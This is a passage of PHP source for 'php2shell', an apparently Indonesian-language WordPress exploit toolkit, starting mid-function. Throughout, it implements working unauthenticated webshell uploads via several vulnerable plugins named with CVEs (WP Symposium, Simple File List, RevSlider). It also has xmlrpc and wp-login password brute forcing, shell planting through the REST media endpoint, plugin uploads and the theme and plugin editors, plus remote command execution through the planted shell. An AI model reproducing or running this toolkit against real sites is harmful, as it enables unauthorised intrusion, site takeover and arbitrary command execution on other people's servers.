    $mj = json_decode((string) $mk['body'], true);
    $newHash = $mj['added'][0]['hash'] ?? '';
    if ($newHash !== '') {
        $url = $upload($newHash);
        if ($url) return $url;
        if (!empty($mj['added'][0]['url'])) return $h->abs($mj['added'][0]['url']) . rawurlencode($shellName);
    }
    return null;
}

// ------------------------------------------------------------------ strategi unauth tambahan

/** upload shell via WP Symposium <= 14.11 (CVE-2014-10021): UploadHandler tanpa validasi ekstensi */
function try_wpsymposium(Http $h, $shellName) {
    $rand = 'p2s' . bin2hex(random_bytes(5));
    $eps = [
        '/wp-content/plugins/wp-symposium/server/php/index.php',
        '/wp-content/plugins/wp-symposium/mobile-files/server/php/index.php',
    ];
    foreach ($eps as $ep) {
        $epUrl = $h->u($ep);
        $dirUrl = substr($epUrl, 0, strrpos($epUrl, '/') + 1);
        $r = $h->request($epUrl, null, [
            'uploader_uid' => '1',
            'uploader_dir' => './' . $rand . '/', // wajib folder random baru: folder existing dihapus dulu oleh handler
            'uploader_url' => $dirUrl,
            'files[]'      => new CURLFile(local_shell_file(), 'application/x-php', $shellName),
        ]);
        if ($r['code'] !== 200) { dbg("wp-symposium $ep: code " . $r['code']); continue; }
        // upload_dir relatif ./<rand>/ -> ikut cwd PHP: folder script (umum) atau docroot
        $cands = [
            $dirUrl . $rand . '/' . $shellName,
            $h->u('/' . $rand . '/' . $shellName),
        ];
        foreach ($cands as $u) {
            if (verify_shell($h, $u)) return $u;
        }
        dbg('wp-symposium ' . $ep . ': upload tidak terverifikasi (body ' . substr(strip_tags($r['body']), 0, 160) . ')');
    }
    return null;
}

/** upload shell via Simple File List <= 4.2.2 (CVE-2020-36847): .png lolos whitelist -> rename ke .php */
function try_simplefilelist(Http $h) {
    $name = 'p2s' . bin2hex(random_bytes(5));
    $dir = '/wp-content/uploads/simple-file-list/'; // default plugin (bisa beda kalau admin ganti setting)
    $now = (string) time();
    $up = $h->request($h->u('/wp-content/plugins/simple-file-list/ee-upload-engine.php'), null, [
        'eeSFL_ID'            => '1',
        'eeSFL_FileUploadDir' => $dir,
        'eeSFL_Timestamp'     => $now,
        'eeSFL_Token'         => md5('unique_salt' . $now),
        'file'                => new CURLFile(local_shell_file(), 'image/png', $name . '.png'),
    ]);
    if ($up['code'] !== 200 || !has($up['body'], 'SUCCESS')) {
        dbg('simple-file-list upload: code ' . $up['code'] . ' body ' . substr(strip_tags($up['body']), 0, 140));
        return null;
    }
    $rn = $h->request($h->u('/wp-content/plugins/simple-file-list/ee-file-engine.php'), http_build_query([
        'eeSFL_ID'     => '1',
        'eeFileOld'    => $name . '.png',
        'eeListFolder' => '/',
        'eeFileAction' => 'Rename|' . $name . '.php',
    ]));
    if ($rn['code'] !== 200 || !has($rn['body'], 'SUCCESS')) {
        dbg('simple-file-list rename: code ' . $rn['code'] . ' body ' . substr(strip_tags($rn['body']), 0, 140));
        return null;
    }
    return $h->u($dir . $name . '.php');
}

/** zip utk revslider update_plugin: cuma revslider/<shell> (tanpa revslider.php biar plugin asli gak ketimpa) */
function revslider_zip_file($shellName) {
    $zipPath = sys_get_temp_dir() . DIRECTORY_SEPARATOR . 'p2s_revslider.zip';
    $ok = zip_store_manual($zipPath, [['revslider/' . $shellName, shell_code()]]);
    return $ok ? $zipPath : null;
}

/** upload shell via RevSlider <= 3.0.95 (CVE-2014-9735): admin-ajax update_plugin tanpa auth */
function try_revslider(Http $h, $shellName) {
    $zip = revslider_zip_file($shellName);
    if (!$zip) return null;
    $r = $h->request($h->u('/wp-admin/admin-ajax.php'), null, [
        'action'        => 'revslider_ajax_action',
        'client_action' => 'update_plugin',
        'update_file'   => new CURLFile($zip, 'application/zip', 'revslider.zip'),
    ]);
    // sukses: body memuat "Update in progress" (walau abis itu error "Wrong update extracted folder", zip sudah terlanjur diekstrak)
    if ($r['code'] !== 200 || !has($r['body'], 'Update in progress')) {
        dbg('revslider: code ' . $r['code'] . ' body ' . substr(strip_tags($r['body']), 0, 140));
        return null;
    }
    return $h->u('/wp-content/plugins/revslider/temp/update_extract/revslider/' . $shellName);
}

// ------------------------------------------------------------------ strategi 2..5: butuh kredensial
function try_rest_media(Http $h, $shellName) {
    $nonce = get_rest_nonce($h);
    $body = (string) file_get_contents(local_shell_file());
    $headers = [
        'Content-Type: application/octet-stream',
        'Content-Disposition: attachment; filename="' . $shellName . '"',
    ];
    if ($nonce) $headers[] = 'X-WP-Nonce: ' . $nonce;
    $r = $h->request($h->u('/?rest_route=/wp/v2/media'), $body, null, $headers);
    $j = json_decode($r['body'], true);
    if (is_array($j) && !empty($j['source_url'])) return $j['source_url'];
    if (is_array($j) && !empty($j['link'])) return $j['link'];
    dbg('rest media: ' . substr(trim((string) ($j['message'] ?? $r['body'])), 0, 160));
    return null;
}

function try_async_upload(Http $h, $shellName) {
    $files = [
        'async-upload' => new CURLFile(local_shell_file(), 'application/octet-stream', $shellName),
        'name'         => $shellName,
        'htmlupload'   => '',
        'post_id'      => '0',
    ];
    $r = $h->request($h->u('/wp-admin/async-upload.php'), null, $files);
    if ($r['code'] === 200) {
        $j = json_decode($r['body'], true);
        if (is_array($j) && !empty($j['url'])) return $j['url'];
        if (preg_match('#(https?://[^\s"\']*uploads/[^\s"\']*' . preg_quote($shellName, '#') . ')#i', $r['body'], $m)) return $m[1];
    }
    dbg('async-upload: code ' . $r['code']);
    return null;
}

function try_plugin_upload(Http $h) {
    $g = $h->request($h->u('/wp-admin/plugin-install.php?tab=upload'));
    if ($g['code'] !== 200) return null;
    $page = parse_editor_page($g['body']);
    $files = $page['fields']; // _wpnonce, _wp_http_referer, dst
    $files['pluginzip'] = new CURLFile(plugin_zip_file(), 'application/zip', 'p2s_plugin.zip');
    $files['install-plugin-submit'] = 'Install Now';
    $r = $h->request($h->u('/wp-admin/update.php?action=upload-plugin'), null, $files);
    if ($r['code'] === 200 && !has($r['body'], 'wp-upload-form')) {
        return $h->u('/wp-content/plugins/p2sshell/p2sshell.php');
    }
    dbg('plugin upload: code ' . $r['code']);
    return null;
}

function parse_editor_page($html) {
    $fields = [];
    if (preg_match_all('/<input[^>]*type=["\']hidden["\'][^>]*>/i', $html, $m)) {
        foreach ($m[0] as $tag) {
            $name = null; $value = '';
            if (preg_match('/name=["\']([^"\']+)["\']/i', $tag, $nm)) $name = $nm[1];
            if (preg_match('/value=["\']([^"\']*)["\']/i', $tag, $vm)) $value = $vm[1];
            if ($name !== null && $name !== '') $fields[$name] = $value;
        }
    }
    $content = null;
    if (preg_match('/<textarea[^>]+name=["\']newcontent["\'][^>]*>(.*?)<\/textarea>/s', $html, $m)) {
        $content = html_entity_decode($m[1], ENT_QUOTES, 'UTF-8');
    }
    return ['fields' => $fields, 'content' => $content];
}

/** daftar tema dari dropdown <select name="theme"> di theme-editor.php: [slug => selected?] */
function parse_theme_select($html) {
    $themes = [];
    if (preg_match('/<select[^>]+name=["\']theme["\'][^>]*>(.*?)<\/select>/is', $html, $m)) {
        if (preg_match_all('/<option[^>]*value=["\']([^"\']+)["\'][^>]*>/i', $m[1], $mm, PREG_SET_ORDER)) {
            foreach ($mm as $o) $themes[$o[1]] = (bool) preg_match('/\bselected\b/i', $o[0]);
        }
    }
    return $themes;
}

/** daftar file editable sebuah tema dari sidebar #templateside: [file => true] */
function parse_theme_files($html, $theme) {
    $files = [];
    if (preg_match_all('/theme-editor\.php\?([^"\'<>]+)/i', $html, $m)) {
        foreach ($m[1] as $qs) {
            $qs = html_entity_decode($qs, ENT_QUOTES, 'UTF-8');
            parse_str($qs, $q);
            if (isset($q['theme'], $q['file']) && $q['theme'] === $theme && $q['file'] !== '') $files[$q['file']] = true;
        }
    }
    return array_keys($files);
}

function try_theme_editor(Http $h, array $fallbackThemes = []) {
    // halaman default: cari semua tema yang bisa diedit + tema aktif (selected)
    $base = $h->request($h->u('/wp-admin/theme-editor.php'));
    if ($base['code'] !== 200) return null;
    $themes = parse_theme_select($base['body']);
    if (!$themes) { foreach ($fallbackThemes as $t) $themes[$t] = false; }
    if (!$themes) return null;
    // tema non-aktif dulu: edit tema aktif memicu loopback check WP (lambat / bisa rollback)
    $inactive = []; $active = [];
    foreach ($themes as $t => $sel) { if ($sel) $active[] = $t; else $inactive[] = $t; }
    $order = array_merge($inactive, $active);
    $prio = ['404.php' => 1, 'index.php' => 2, 'header.php' => 3, 'footer.php' => 4, 'single.php' => 5, 'page.php' => 6, 'archive.php' => 7, 'search.php' => 8, 'comments.php' => 9];
    $fallbackFiles = ['404.php', 'index.php', 'header.php', 'footer.php', 'single.php', 'page.php', 'functions.php'];

    foreach ($order as $theme) {
        $tr = $h->request($h->u('/wp-admin/theme-editor.php?theme=' . urlencode($theme)));
        if ($tr['code'] !== 200) { dbg("theme editor: gagal buka tema $theme"); continue; }
        $files = parse_theme_files($tr['body'], $theme);
        if (!$files) $files = $fallbackFiles;
        $files = array_values(array_filter($files, function ($f) { return preg_match('/\.php$/i', $f); }));
        if (!$files) { dbg("theme editor: tema $theme tidak punya file php editable"); continue; }
        usort($files, function ($a, $b) use ($prio) {
            $pa = $prio[basename($a)] ?? 50; $pb = $prio[basename($b)] ?? 50;
            return $pa === $pb ? strlen($a) <=> strlen($b) : $pa <=> $pb;
        });
        foreach ($files as $file) {
            $r = $h->request($h->u('/wp-admin/theme-editor.php?theme=' . urlencode($theme) . '&file=' . rawurlencode($file)));
            if ($r['code'] !== 200) { dbg("theme editor: $theme/$file code " . $r['code']); continue; }
            $page = parse_editor_page($r['body']);
            if ($page['content'] === null || empty($page['fields'])) continue;
            $loaded = $page['fields']['file'] ?? '';
            if ($loaded !== $file) { dbg("theme editor: $theme/$file tidak sesuai (loaded: $loaded)"); continue; }
            if (($page['fields']['theme'] ?? '') !== $theme) continue;
            $postFields = $page['fields'];
            $postFields['newcontent'] = inject_snippet($page['content']);
            $postFields['submit'] = 'Update File';
            $post = $h->request($h->u('/wp-admin/theme-editor.php'), http_build_query($postFields));
            if ($post['code'] === 200) {
                dbg("theme editor: $theme/$file OK");
                return $h->u('/wp-content/themes/' . $theme . '/' . $file);
            }
            dbg("theme editor $theme/$file: POST code " . $post['code']);
        }
    }
    return null;
}

function try_plugin_editor(Http $h) {
    $r = $h->request($h->u('/wp-admin/plugins.php'));
    if ($r['code'] !== 200) return null;
    $actives = []; $others = [];
    if (preg_match_all('/<tr\b([^>]*)>/i', $r['body'], $m)) {
        foreach ($m[1] as $attrs) {
            if (preg_match('/data-plugin=["\']([^"\']+)["\']/i', $attrs, $pm)) {
                if (preg_match('/\bactive\b/i', $attrs)) $actives[] = $pm[1];
                else $others[] = $pm[1];
            }
        }
    }
    // plugin non-aktif dulu: save plugin aktif memicu loopback check WP (100s / rollback kalau loopback gagal)
    foreach ([$others, $actives] as $group) {
        $pages = [];
        foreach ($group as $main) {
            $r2 = $h->request($h->u('/wp-admin/plugin-editor.php?plugin=' . urlencode($main)));
            if ($r2['code'] !== 200) continue;
            $len = strlen($r2['body']);
            if ($len > 700000) { dbg("plugin editor: skip $main (file besar, $len bytes)"); continue; }
            $pages[$main] = ['len' => $len, 'body' => $r2['body']];
        }
        uasort($pages, function ($a, $b) { return $a['len'] <=> $b['len']; });
        foreach ($pages as $main => $p) {
            $page = parse_editor_page($p['body']);
            if ($page['content'] === null || empty($page['fields'])) continue;
            if (($page['fields']['plugin'] ?? '') !== $main) { dbg("plugin editor: $main tidak sesuai (loaded: " . ($page['fields']['plugin'] ?? '?') . ")"); continue; }
            $postFields = $page['fields'];
            $postFields['newcontent'] = inject_snippet($page['content']);
            $postFields['submit'] = 'Update File';
            $post = $h->request($h->u('/wp-admin/plugin-editor.php'), http_build_query($postFields));
            if ($post['code'] === 200) {
                dbg("plugin editor: $main OK");
                return $h->u('/wp-content/plugins/' . $main);
            }
            dbg("plugin editor $main: POST code " . $post['code']);
        }
    }
    return null;
}

// ------------------------------------------------------------------ acquire shell (orchestrator)
function acquire_shell(Http $h, array $opts, array $recon = []) {
    $shellName = $opts['shell'] ?: 'p2s.php';
    $uploadsUrl = $recon['uploads']['url'] ?? $h->u('/wp-content/uploads/');

    // 0) cache / shell lama masih hidup?
    $st = load_state($h->base);
    if (!empty($st['shell']['url']) && verify_shell($h, $st['shell']['url'])) {
        ok('shell cache masih hidup: ' . $st['shell']['url']);
        return $st['shell'];
    }

    // 1) wp-file-manager (jalur unauth) — cek juga via file utama kalau readme.txt gak ada
    $wfm = wfm_check($h, $recon['plugins'] ?? []);
    if (!empty($wfm['plugin'])) {
        info('wp-file-manager terdeteksi' . (!empty($wfm['version']) ? ' v' . $wfm['version'] : '') . ' -> coba jalur elFinder (unauth)...');
        $url = try_elfinder($h, $uploadsUrl, $shellName);
        if ($url && verify_shell($h, $url)) {
            $shell = ['url' => $url, 'type' => 'elfinder (wp-file-manager)', 'user' => null];
            save_state($h->base, ['shell' => $shell]);
            return $shell;
        }
        warn('jalur wp-file-manager gagal / connector terkunci');
    }

    // 1b) plugin unauth lain di vuln_db (semua tanpa kredensial)
    $unauth = [
        ['slug' => 'simple-file-list', 'type' => 'simple-file-list (png -> php rename)',
         'fn' => function () use ($h) { return try_simplefilelist($h); },
         'hint' => 'butuh plugin aktif + folder wp-content/uploads/simple-file-list'],
        ['slug' => 'revslider', 'type' => 'revslider (update_plugin zip)',
         'fn' => function () use ($h, $shellName) { return try_revslider($h, $shellName); },
         'hint' => 'butuh plugin aktif + admin-ajax terbuka'],
        ['slug' => 'wp-symposium', 'type' => 'wp-symposium (UploadHandler)',
         'fn' => function () use ($h, $shellName) { return try_wpsymposium($h, $shellName); },
         'hint' => 'butuh endpoint server/php/index.php'],
    ];
    foreach ($unauth as $m) {
        if (!isset($recon['plugins'][$m['slug']])) continue;
        $ver = !empty($recon['plugins'][$m['slug']]['version']) ? ' v' . $recon['plugins'][$m['slug']]['version'] : '';
        info($m['slug'] . $ver . ' terdeteksi -> coba ' . $m['type'] . ' (unauth)...');
        $url = $m['fn']();
        if ($url && verify_shell($h, $url)) {
            $shell = ['url' => $url, 'type' => $m['type'], 'user' => null];
            save_state($h->base, ['shell' => $shell]);
            return $shell;
        }
        warn('jalur ' . $m['slug'] . ' gagal (' . $m['hint'] . ')');
    }

    // 2) dengan kredensial
    $users = $opts['users'] ?: [];
    $passes = $opts['pass'] ?: [];
    if ($users && $passes) {
        $combos = [];
        foreach ($users as $u) foreach ($passes as $p) $combos[] = [$u, $p];
        info('coba login + pasang shell (' . count($combos) . ' kombinasi)...');
        $themes = [];
        if (!empty($recon['themes'])) $themes = array_keys($recon['themes']);
        foreach ($combos as $c) {
            list($u, $p) = $c;
            if (!wp_login($h, $u, $p)) { dbg("login gagal: $u/$p"); continue; }
            ok('login OK: ' . $u);
            $attempts = [
                ['REST media upload', function () use ($h, $shellName) { return try_rest_media($h, $shellName); }],
                ['plugin zip upload', function () use ($h) { return try_plugin_upload($h); }],
                ['theme editor',      function () use ($h, $themes) { return try_theme_editor($h, $themes); }],
                ['plugin editor',     function () use ($h) { return try_plugin_editor($h); }],
            ];
            foreach ($attempts as $i => $a) {
                list($label, $fn) = $a;
                info("strategi: $label");
                $url = $fn();
                if ($url && verify_shell($h, $url)) {
                    $shell = ['url' => $url, 'type' => $label, 'user' => $u];
                    save_state($h->base, ['shell' => $shell]);
                    return $shell;
                }
                dbg("$label: " . var_export($url, true) . ' (verif gagal)');
            }
            warn("login $u OK tapi semua strategi upload/editor gagal");
        }
    } else {
        warn('tidak ada kredensial (-U/-P) dan jalur unauth juga gagal');
        dim('contoh: php php2shell.php -u ' . $h->base . ' shell -U admin -P <password>');
    }
    return null;
}

// ------------------------------------------------------------------ commands
function cmd_scan(Http $h, array $opts) {
    head('RECON');
    $wp = detect_wordpress($h);
    record('target', $h->base);
    if (!$wp['is_wp']) warn('indikasi kuat bukan WordPress? (tetap lanjut)');
    if ($wp['version']) ok('WordPress ' . $wp['version'] . ' (deteksi: ' . $wp['version_src'] . ')');
    else info('versi WP tidak ketemu dari generator/feed/readme');
    if ($wp['login']) ok('wp-login.php ada'); else warn('wp-login.php tidak ketemu');

    $home = $wp['home']['body'];
    $plugins = enum_plugins($h, $home);
    record('plugins', $plugins);
    head('PLUGINS (' . count($plugins) . ')');
    foreach ($plugins as $s => $p) dim(sprintf('%-30s %s', $s, $p['version'] ?: '?'));

    $wfm = wfm_check($h, $plugins);
    record('wp_file_manager', $wfm);
    print_wfm($wfm);

    $themes = enum_themes($h, $home);
    record('themes', $themes);
    head('THEMES (' . count($themes) . ')');
    foreach ($themes as $t => $p) dim(sprintf('%-30s %s', $t, $p['version'] ?: '?'));

    $users = enum_users($h);
    record('users', $users);
    head('USERS (' . count($users) . ')');
    foreach ($users as $u => $p) dim(sprintf('%-20s %s', $u, $p['source']));
    if (!$users) warn('user tidak ketemu (wp-json ditutup & author archive tidak redirect?)');

    $uploads = find_uploads($h, $home);
    record('uploads', $uploads);
    head('UPLOADS');
    if ($uploads['code'] === 200) ok($uploads['url'] . ($uploads['listing'] ? ' (directory listing ON)' : ''));
    else warn('folder uploads tidak bisa diakses langsung (code ' . $uploads['code'] . ')');

    $misc = misc_checks($h);
    record('checks', $misc);
    head('CHECKS UMUM');
    if ($misc['xmlrpc']) ok('xmlrpc.php aktif (brute via multicall bisa)'); else dim('xmlrpc.php mati');
    if ($misc['wp_json']) ok('wp-json REST API aktif'); else dim('wp-json mati / diblok');
    if ($misc['debug_log']) ok('wp-content/debug.log bocor'); else dim('debug.log aman');
    if ($misc['config_backups']) ok('backup wp-config bocor: ' . implode(', ', $misc['config_backups']));
    else dim('backup wp-config aman');

    $hits = vuln_hits($plugins, $wp['version']);
    record('vulns', $hits);
    head('VULN HITS (' . count($hits) . ')');
    if (!$hits) ok('tidak ada kecocokan di DB bawaan');
    foreach ($hits as $v) {
        $cve = !empty($v['cve']) ? ' [' . $v['cve'] . ']' : '';
        say(col('[x]', 'm'), $v['target'] . $cve . ' — ' . $v['title'], 'y');
    }

    head('NEXT STEP');
    dim('php php2shell.php -u ' . $h->base . ' shell -U admin -P admin123');
    dim('php php2shell.php -u ' . $h->base . ' brute -U admin');
    dim('php php2shell.php -u ' . $h->base . ' cmd --cmd "whoami"');

    return ['wp' => $wp, 'plugins' => $plugins, 'themes' => $themes, 'users' => $users, 'uploads' => $uploads, 'misc' => $misc];
}

function cmd_vuln(Http $h, array $opts) {
    head('VULN SCAN');
    $wp = detect_wordpress($h);
    $home = $wp['home']['body'];
    $plugins = enum_plugins($h, $home);
    $users = enum_users($h);
    $misc = misc_checks($h);
    record('target', $h->base);
    record('wp_version', $wp['version']);
    record('plugins', $plugins);
    record('users', $users);
    record('checks', $misc);
    info('plugins terdeteksi: ' . count($plugins) . ' | users: ' . count($users));

    $hits = vuln_hits($plugins, $wp['version']);
    record('vuln_hits', $hits);
    head('HIT DB BAWAN (' . count($hits) . ')');
    if (!$hits) ok('bersih terhadap DB bawaan (bukan berarti aman)');
    foreach ($hits as $v) {
        $cve = !empty($v['cve']) ? ' [' . $v['cve'] . ']' : '';
        say(col('[x]', 'm'), sprintf('%s%s — %s (%s)', $v['target'], $cve, $v['title'], $v['type']), 'y');
        if (!empty($v['unknown_version'])) dim('   versi plugin tidak diketahui -> cek readme.txt-nya manual');
    }

    head('TEMUAN UMUM');
    if ($misc['xmlrpc']) ok('xmlrpc.php aktif'); else dim('xmlrpc.php mati');
    if ($misc['wp_json']) ok('wp-json aktif'); else dim('wp-json mati');
    if (count($users)) ok('user enumeration: ' . implode(', ', array_keys($users))); else dim('user enumeration: tidak bisa');
    if ($misc['debug_log']) ok('debug.log bocor'); else dim('debug.log aman');
    if ($misc['config_backups']) ok('backup config: ' . implode(', ', $misc['config_backups'])); else dim('backup config: aman');
    $wfm = wfm_check($h, $plugins);
    record('wp_file_manager', $wfm);
    print_wfm($wfm);
}

function cmd_enum(Http $h, array $opts) {
    head('ENUM');
    $wp = detect_wordpress($h);
    $home = $wp['home']['body'];
    record('target', $h->base);
    record('wp', $wp);
    if ($wp['version']) ok('WP ' . $wp['version']); else warn('versi WP: ?');

    $plugins = enum_plugins($h, $home);
    record('plugins', $plugins);
    head('PLUGINS');
    if (!$plugins) warn('tidak ada plugin ketemu');
    foreach ($plugins as $s => $p) {
        say(col('  ' . $s, 'w'), str_pad((string) ($p['version'] ?: '?'), 14) . ' [' . $p['source'] . ']' . ($p['readme'] ? '' : ' (readme: -)'), 'br');
    }
    $wfm = wfm_check($h, $plugins);
    record('wp_file_manager', $wfm);
    print_wfm($wfm);

    $themes = enum_themes($h, $home);
    record('themes', $themes);
    head('THEMES');
    foreach ($themes as $t => $p) say(col('  ' . $t, 'w'), (string) ($p['version'] ?: '?'), 'br');

    $users = enum_users($h);
    record('users', $users);
    head('USERS');
    foreach ($users as $u => $p) say(col('  ' . $u, 'w'), ($p['name'] !== '' ? $p['name'] . ' — ' : '') . $p['source'], 'br');
    if (!$users) warn('users: tidak ketemu');

    $uploads = find_uploads($h, $home);
    record('uploads', $uploads);
    head('UPLOADS');
    if ($uploads['code'] === 200) ok($uploads['url'] . ' (code 200' . ($uploads['listing'] ? ', listing ON' : '') . ')');
    else warn($uploads['url'] . ' (code ' . $uploads['code'] . ', directory listing tidak dicek)');
    foreach ($uploads['paths'] as $p) dim('media path: ' . $p);
}

function cmd_brute(Http $h, array $opts) {
    $users = $opts['users'] ?: ['admin'];
    $passes = $opts['pass'] ?: common_passwords();
    $combos = [];
    foreach ($users as $u) foreach ($passes as $p) $combos[] = [$u, $p];
    head('BRUTE FORCE (' . count($users) . ' user x ' . count($passes) . ' pass = ' . count($combos) . ' kombinasi)');
    $x = $h->request($h->u('/xmlrpc.php'));
    $useXml = ($x['code'] === 200 || $x['code'] === 405 || has($x['body'], 'XML-RPC'));
    record('method', $useXml ? 'xmlrpc multicall' : 'wp-login.php');
    info('metode: ' . ($useXml ? 'xmlrpc.php multicall' : 'wp-login.php (xmlrpc mati/diblok)'));
    $found = $useXml ? brute_xmlrpc($h, $combos) : brute_login($h, $combos);
    record('brute_hits', $found);
    head('HASIL');
    if (!$found) bad('tidak ada kombinasi yang cocok');
    foreach ($found as $f) {
        ok($f['user'] . ' : ' . $f['pass']);
        dim('   -> php php2shell.php -u ' . $h->base . ' shell -U ' . $f['user'] . ' -P ' . $f['pass']);
    }
}

function gather_recon(Http $h) {
    $wp = detect_wordpress($h);
    $home = $wp['home']['body'];
    return [
        'wp'      => $wp,
        'plugins' => enum_plugins($h, $home),
        'themes'  => enum_themes($h, $home),
        'uploads' => find_uploads($h, $home),
        'users'   => enum_users($h),
    ];
}

function cmd_shell(Http $h, array $opts) {
    head('PHP2SHELL — cari webshell');
    record('target', $h->base);
    $recon = gather_recon($h);
    $shell = acquire_shell($h, $opts, $recon);
    if (!$shell) {
        bad('shell belum dapat');
        dim('butuh: plugin vulnerable (wp-file-manager / simple-file-list / revslider / wp-symposium) ATAU kredensial (-U/-P)');
        record('shell', null);
        exit(1);
    }
    head('SHELL OK');
    ok($shell['url']);
    say(col('   type : ', 'br'), $shell['type'], 'w');
    if (!empty($shell['user'])) say(col('   user : ', 'br'), $shell['user'], 'w');
    dim('pakai: ' . $shell['url'] . '?p2s=<command>');
    dim('atau : php php2shell.php -u ' . $h->base . ' cmd --cmd "whoami"');
    record('shell', $shell);
}

function cmd_cmd(Http $h, array $opts) {
    global $G;
    if ($opts['cmd'] === null || $opts['cmd'] === '') { bad('pakai --cmd "<command>"'); exit(1); }
    $shellUrl = $opts['shell_url'];
    if (!$shellUrl) {
        $st = load_state($h->base);
        $shellUrl = $st['shell']['url'] ?? null;
        if ($shellUrl && !verify_shell($h, $shellUrl)) $shellUrl = null;
    }
    if (!$shellUrl) {
        warn('belum ada shell -> cari dulu...');
        $recon = gather_recon($h);
        $shell = acquire_shell($h, $opts, $recon);
        if (!$shell) { bad('shell belum dapat (kasih -U/-P atau plugin vulnerable)'); exit(1); }
        $shellUrl = $shell['url'];
    }
    head('CMD: ' . $opts['cmd']);
    info('via ' . $shellUrl);
    $r = $h->request($shellUrl . (has($shellUrl, '?') ? '&' : '?') . 'p2s=' . urlencode($opts['cmd']));
    if ($r['code'] !== 200) bad('shell merespons code ' . $r['code']);
    if (!$G['json']) fwrite(STDOUT, rtrim($r['body']) . PHP_EOL);
    record('cmd', ['cmd' => $opts['cmd'], 'shell' => $shellUrl, 'output' => $r['body']]);
}

function cmd_exploit(Http $h, array $opts) {
    $recon = cmd_scan($h, $opts);
    head('AUTO SHELL');
    $shell = acquire_shell($h, $opts, $recon);
    if (!$shell) { bad('shell belum dapat'); record('shell', null); exit(1); }
    head('SHELL OK');
    ok($shell['url'] . '  [' . $shell['type'] . ']');
    dim('pakai: ' . $shell['url'] . '?p2s=<command>');
    record('shell', $shell);
}

function cmd_selftest() {
    head('SELFTEST');
    // 1) version compare
    $a = version_compare('6.8', '6.8', '<=') && version_compare('6.9', '6.8', '>') && version_compare('2.4.1', '2.4', '>');
    $a ? ok('version_compare OK') : bad('version_compare SALAH');
    // 2) xmlrpc build + parse
    $xml = build_multicall([['admin', 'p@ss<w> & co'], ['b', 'c']]);
    $okBuild = has($xml, 'system.multicall') && has($xml, 'p@ss&lt;w&gt;');
    $okBuild ? ok('build_multicall OK') : bad('build_multicall');
    $fixture = '<?xml version="1.0"?><methodResponse><params><param><value><array><data>'
        . '<value><struct><member><name>isAdmin</name><value><boolean>1</boolean></value></member></struct></value>'
        . '<value><struct><member><name>faultCode</name><value><int>403</int></value></member>'
        . '<member><name>faultString</name><value><string>Incorrect username or password.</string></value></member></struct></value>'
        . '</data></array></value></param></params></methodResponse>';
    $res = parse_multicall($fixture);
    $okParse = is_array($res) && count($res) === 2 && $res[0]['ok'] === true && $res[1]['ok'] === false;
    $okParse ? ok('parse_multicall OK') : bad('parse_multicall: ' . var_export($res, true));
    // 3) shell code lint
    $f = sys_get_temp_dir() . DIRECTORY_SEPARATOR . 'p2s_selftest_shell.php';
    file_put_contents($f, shell_code());
    exec(escapeshellarg(PHP_BINARY) . ' -l ' . escapeshellarg($f) . ' 2>&1', $o1, $rc1);
    $rc1 === 0 ? ok('shell_code lint OK') : bad('shell_code lint: ' . implode("\n", $o1));
    // 4) editor snippet lint
    $f2 = $f . '2';
    file_put_contents($f2, "<?php echo 1; ?>" . editor_snippet());
    exec(escapeshellarg(PHP_BINARY) . ' -l ' . escapeshellarg($f2) . ' 2>&1', $o2, $rc2);
    $rc2 === 0 ? ok('editor_snippet lint OK') : bad('editor_snippet lint: ' . implode("\n", $o2));
    // 5) manual zip
    $zp = sys_get_temp_dir() . DIRECTORY_SEPARATOR . 'p2s_selftest.zip';
    zip_store_manual($zp, [['a/b.txt', 'hello']]);
    (is_file($zp) && filesize($zp) > 40) ? ok('manual zip OK (' . filesize($zp) . ' bytes)') : bad('manual zip');
    // 6) plugin zip + lint isi plugin (header + shell code)
    $pz = plugin_zip_file();
    $okZip = is_file($pz) && filesize($pz) > 100 && class_exists('ZipArchive');
    if ($okZip) {
        $z = new ZipArchive();
        $okZip = ($z->open($pz) === true);
        $main = $okZip ? $z->getFromName('p2sshell/p2sshell.php') : false;
        if ($okZip) $z->close();
        if ($main !== false) {
            $f3 = $f . '3';
            file_put_contents($f3, $main);
            exec(escapeshellarg(PHP_BINARY) . ' -l ' . escapeshellarg($f3) . ' 2>&1', $o3, $rc3);
            $okZip = ($rc3 === 0);
            if ($rc3 !== 0) bad('plugin_zip_file lint: ' . implode("\n", $o3));
        } else { $okZip = false; }
    }
    $okZip ? ok('plugin_zip_file OK (' . filesize($pz) . ' bytes, lint bersih)') : bad('plugin_zip_file');
    // 7) revslider zip: cuma 1 entry revslider/<shell>
    $rz = revslider_zip_file('p2s.php');
    $okRz = $rz && is_file($rz);
    if ($okRz) {
        $z = new ZipArchive();
        $okRz = ($z->open($rz) === true);
        $names = [];
        if ($okRz) { for ($i = 0; $i < $z->numFiles; $i++) $names[] = $z->getNameIndex($i); $z->close(); }
        $okRz = (count($names) === 1 && $names[0] === 'revslider/p2s.php');
        if (!$okRz) bad('revslider_zip_file isi: ' . implode(', ', $names));
    }
    $okRz ? ok('revslider_zip_file OK (' . filesize($rz) . ' bytes)') : bad('revslider_zip_file');
    // 8) vuln_db <-> probe slug + matching versi
    $dbSlugs = array_column(vuln_db()['plugins'], 'slug');
    $missing = array_diff($dbSlugs, probe_plugin_slugs());
    $hits = vuln_hits([
        'wp-file-manager'  => ['version' => '6.8'],
        'simple-file-list' => ['version' => '4.2.2'],
        'revslider'        => ['version' => '3.0.95'],
        'wp-symposium'     => ['version' => '14.11'],
    ], null);
    $notHit = array_diff($dbSlugs, array_column($hits, 'slug'));
    ($missing || $notHit) ? bad('vuln_db/probe: missing=' . implode(',', $missing) . ' nothit=' . implode(',', $notHit))
        : ok('vuln_db + probe slug sinkron (' . count($dbSlugs) . ' plugin)');
    head('SELFTEST SELESAI');
}

// ------------------------------------------------------------------ args & main
function usage() {
    $t = "\n  php2shell v" . P2S_VERSION . " — WordPress Exploit Toolkit (konsep: php2shell)\n" . <<<TXT

  Pemakaian:
    php php2shell.php -u <url> [action] [options]

  Actions:
    scan      Recon lengkap + ringkasan vuln (default)
    vuln      Scan kerentanan (DB CVE bawaan + generic checks)
    enum      Enumerasi mendalam: plugin+versi, theme, user, uploads
    brute     Brute force login (xmlrpc multicall / wp-login)
    shell     Cari & pasang webshell (plugin unauth / login+upload / editor)
    cmd       Jalankan command lewat webshell      --cmd "id"
    exploit   scan + shell sekaligus (auto)
    selftest  Tes internal tool

  Options:
    -u, --url URL         target WordPress (wajib)
        --path /blog      kalau WP tidak di root
    -U, --user U1,U2      username (boleh @file.txt)
    -P, --pass P1,P2      password  (boleh @file.txt)
        --cmd CMD         command untuk action cmd
        --shell-name N    nama webshell (default: p2s.php)
        --shell-url URL   pakai shell yang sudah ada
